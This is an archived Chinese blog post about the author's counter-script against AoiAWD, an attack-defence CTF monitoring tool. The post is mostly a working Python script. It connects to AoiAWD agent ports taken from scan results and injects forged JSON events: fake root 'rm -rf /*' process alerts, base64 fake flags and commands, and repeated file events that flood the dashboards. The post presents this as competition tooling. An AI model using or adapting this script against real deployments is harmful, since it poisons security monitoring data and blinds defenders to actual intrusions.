---
title: AoiAWD反制脚本 | s1rius' space
author: s1rius
blog_name: s1rius' space
blog_url: https://blog.s1rius.space/
source_url: https://blog.s1rius.space/2024/05/untiAoi
published_at: '2024-05-16'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- s1rius
- sec
- ctf
- web
- technology
summary: AoiAWD脏数据注入脚本
license: 版权归原作者所有
content_hash: sha256:8acac3bf60e1f25a164b6731a4010129e5fd443ae3900761c1889e50891a8239
---

> **原文标题**：AoiAWD反制脚本 | s1rius' space
> **作者 / 博客**：s1rius（[s1rius' space](https://blog.s1rius.space/)）
> **原文链接**：<https://blog.s1rius.space/2024/05/untiAoi>
> **发布日期**：2024-05-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

S1riusのAI摘要

MiMo-2.6-Flash

这里是S1rius AI，这篇文章介绍了AoiAWD反制脚本的开发背景和思路。作者因为多次在awd比赛中遇到崩溃问题，经过研究后开发了这个反制脚本，旨在解决后端未验证来自靶机数据导致的脏数据污染问题。脚本可以投放到AoiAWD的各个数据展示页面，包括告警页面。作者计划在未来重写一个基于go语言的AWD监测防御系统，并邀请有经验的玩家提供数据和反馈。

AoiAWD反制脚本

## AoiAWD 反制脚本

### 起因

在经历过 awd 比赛中 AoiAWD 多次崩溃后(长城杯 虽然最后还是进决赛摸鱼了)

赛后研究了一下

开发了这个反制脚本

由于打点队友喜欢用 gogo

所以这个脚本支持 gogo 扫描结果

### 思路

发现后端未验证来自靶机的数据

因此存在脏数据污染

针对此开发脚本

可向 AoiAWD 的各个数据展示页面投放脏数据

包括告警页面

### 脚本

再此公布本脚本，希望下次 awd 遇见的时候别打我，谢谢 QAQ

Python

```python
import re
import socket

f = open("./ip.txt", "r+")
url_list = f.readlines()

for i in url_list:
    pattern = r"tcp://(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d+)"
    match = re.search(pattern, i, 0)
    if match:
        i = match.group(0).split("//")[1]
        p = int(i.split(":")[1])
        i = i.split(":")[0]
        server_address = (i, p)  # 替换SERVER_IP和SERVER_PORT为实际值
        data = '{"type":"ping"}\n'
        data2 = '{"type":"new_process","data":{"pid":"114514","ppid":"114514","uid":"0","username":"root","cmd":"rm -rf /*","param":"su root rm -rf /*"}}\n'
        data3 = '{"type":"file","data":{"path":"/update/score_points","mode":33188,"event":256,"size":114514,"content":"ZmxhZ3tDcmF6eV9UaHVydGhkYXlfdl9tZV81MH0="}}\n'
        data4 = '{"type":"web","data":{"scipt":"/var/www/html/rce.php","method":"post","uri":"127.0.0.1/rce.php","remote":"127.0.0.1","buffer":"{\\"flag\\":\\"flag{Crazy_Thurthday_v_me_50}\\"}"}}\n'
        data5 = '{"type":"pwn","data":{"file":"catflag","type":"stdin","pid":"123","maps":"su root rm -rf /*"}}\n'
        data6 = '{"type":"pwn","data":{"file":"catflag","type":"stdin","pid":"123","maps":"su root rm -rf /*"}}\n'
        data7 = '{"type":"file","data":{"path":"/114514","mode":33188,"event":256,"size":114514,"content":"c3Ugcm9vdCBybSAtcmYgLyo="}}\n'
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            try:
                sock.settimeout(1)
                sock.connect(server_address)
                sock.sendall(data.encode("utf-8"))
                tmp = sock.recvfrom(1024)
                if "pong" in str(tmp):
                    sock.sendall(data2.encode("utf-8"))
                    sock.sendall(data3.encode("utf-8"))
                    sock.sendall(data4.encode("utf-8"))
                    for j in range(60):
                        sock.sendall(data7.encode("utf-8"))
                    sock.sendall(data6.encode("utf-8"))
                    sock.sendall(data5.encode("utf-8"))
                    print(f"[+] {i}\n")
                    sock.close()
                else:
                    print(
                        f"\n[-] --------------------------------{i}-------------------------------------\n"
                    )
            except Exception as e:
                print(f"An error occurred: {e}")
```

### Next

由于分析了各个 AWD 防御工具(Aoi、wathbird 等)

决定模仿 aoi、并借鉴其他各个工具

重写一个基于 go(gin 或 iris 大概率会用 gin)的 AWD 监测防御系统

但是目前没有时间开发别问，问就是鸽

预计会在 2026 年 5 月问世

如果师傅们有留存的各个 AWD 比赛的流量等数据

以及分析了解过官方 check 机制的师傅

以及有大量参加 AWD 经验的大师傅

欢迎联系本菜鸡

[#awd](/tags/awd/) [#AoiAWD](/tags/AoiAWD/) [#反制脚本](/tags/%E5%8F%8D%E5%88%B6%E8%84%9A%E6%9C%AC/)

**文章作者：** [s1rius](https://blog.s1rius.space)

**本文链接：** <https://blog.s1rius.space/2024/05/untiAoi/>

**版权声明：**
本博客所有文章除特别声明外，均采用
 [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)
许可协议，转载请注明出处！

打赏支持      复制文章链接
